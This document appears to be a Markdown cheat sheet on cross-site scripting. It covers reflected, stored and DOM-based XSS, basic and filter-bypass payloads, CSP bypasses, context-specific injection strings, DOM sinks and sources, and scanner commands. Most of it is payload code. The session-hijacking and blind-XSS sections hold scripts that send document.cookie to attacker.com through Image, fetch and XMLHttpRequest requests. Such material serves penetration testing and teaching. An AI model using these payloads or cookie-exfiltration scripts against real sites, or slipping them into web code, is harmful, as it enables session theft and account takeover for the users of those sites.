# ⚡ Cross-Site Scripting (XSS)

## Overview

XSS allows attackers to inject malicious scripts into web pages viewed by other users. The browser executes the script in the context of the vulnerable website, enabling session theft, phishing, and more.

---

## Types

### 1. Reflected XSS
Payload is reflected off the server in the immediate response.

```
http://target.com/search?q=<script>alert(1)</script>
```

### 2. Stored XSS
Payload is stored on the server and served to other users.

Common locations: comment fields, profile bio, product reviews, forum posts.

### 3. DOM-based XSS
Payload is executed via client-side JavaScript without touching the server.

```javascript
// Vulnerable sink
document.getElementById('output').innerHTML = location.hash.slice(1);
// Payload in URL: http://target.com/page#<img src=x onerror=alert(1)>
```

---

## Basic Payloads

```html
<script>alert(1)</script>
<script>alert(document.domain)</script>
<script>alert(document.cookie)</script>
<img src=x onerror=alert(1)>
<svg onload=alert(1)>
<body onload=alert(1)>
<iframe src="javascript:alert(1)">
<a href="javascript:alert(1)">Click</a>
```

---

## Filter Bypass Payloads

### Tag/Attribute Tricks
```html
<!-- Mixed case -->
<ScRiPt>alert(1)</ScRiPt>
<IMG SRC=x OnErRoR=alert(1)>

<!-- No quotes required -->
<img src=x onerror=alert(1)>

<!-- Double encoding -->
%3Cscript%3Ealert(1)%3C/script%3E

<!-- HTML entities -->
&lt;script&gt;alert(1)&lt;/script&gt;

<!-- Null bytes -->
<scr\x00ipt>alert(1)</scr\x00ipt>

<!-- Protocol tricks -->
<a href="jAvAsCrIpT:alert(1)">click</a>
<a href="&#106;&#97;&#118;&#97;&#115;&#99;&#114;&#105;&#112;&#116;&#58;alert(1)">click</a>
```

### Event Handlers
```html
onmouseover, onfocus, onblur, onchange, onclick, ondblclick
onkeydown, onkeyup, onkeypress
ontransitionend, onanimationend
onerror (img, video, audio, iframe)
onload (body, img, svg, iframe)
```

### CSP Bypass
```html
<!-- If unsafe-inline is allowed -->
<script>alert(1)</script>

<!-- Script gadgets / existing whitelisted scripts -->
<!-- JSONP endpoint abuse -->
<script src="//target.com/api/jsonp?callback=alert(1)"></script>

<!-- data: URI (if allowed) -->
<object data="data:text/html,<script>alert(1)</script>">

<!-- Dangling markup injection -->
<img src="https://attacker.com/
```

---

## Context-Specific Injection

### Inside HTML Attribute (quoted)
```
" onmouseover="alert(1)
' onmouseover='alert(1)
```

### Inside HTML Attribute (unquoted)
```
x onmouseover=alert(1)
```

### Inside `<script>` Block
```javascript
// If injecting into var x = "USER_INPUT";
"; alert(1);//
\"; alert(1);//
```

### Inside URL Context
```
javascript:alert(1)
```

### Template Literal (JS backtick)
```javascript
`${alert(1)}`
```

---

## XSS to Session Hijacking

```javascript
// Send cookie to attacker server
<script>
  var i=new Image();
  i.src='https://attacker.com/steal?c='+document.cookie;
</script>

// Fetch-based exfil
<script>
  fetch('https://attacker.com/?c='+btoa(document.cookie));
</script>
```

---

## Blind XSS Payloads

Used when you cannot see the output (e.g., admin panels, logs).

```html
<!-- Using XSS Hunter or similar OOB service -->
<script src="https://YOUR_ID.xss.ht"></script>

<script>
  var xhr = new XMLHttpRequest();
  xhr.open('GET','https://attacker.com/blind?cookie='+btoa(document.cookie));
  xhr.send();
</script>
```

Tools: [XSS Hunter](https://xsshunter.com/), [Canarytokens](https://canarytokens.org/)

---

## DOM Sinks to Look For

```javascript
document.write()
document.writeln()
element.innerHTML
element.outerHTML
element.insertAdjacentHTML()
eval()
setTimeout() / setInterval()  (when passed a string)
location.href = untrusted;
```

---

## Sources (User-Controlled Input)

```javascript
location.href
location.hash
location.search
document.URL
document.referrer
document.cookie
window.name
postMessage data
```

---

## Tools

- **Dalfox** – Fast XSS scanning tool
- **XSStrike** – Advanced XSS detection suite
- **Burp Suite Scanner** – Active scan for XSS
- **XSS Hunter** – Blind XSS callback platform

```bash
# Dalfox basic scan
dalfox url "http://target.com/search?q=test"

# XSStrike
python3 xsstrike.py -u "http://target.com/search?q=test"
```

---

## References

- [PortSwigger XSS Labs](https://portswigger.net/web-security/cross-site-scripting)
- [PayloadsAllTheThings - XSS](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/XSS%20Injection)
- [OWASP XSS Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Cross_Site_Scripting_Prevention_Cheat_Sheet.html)
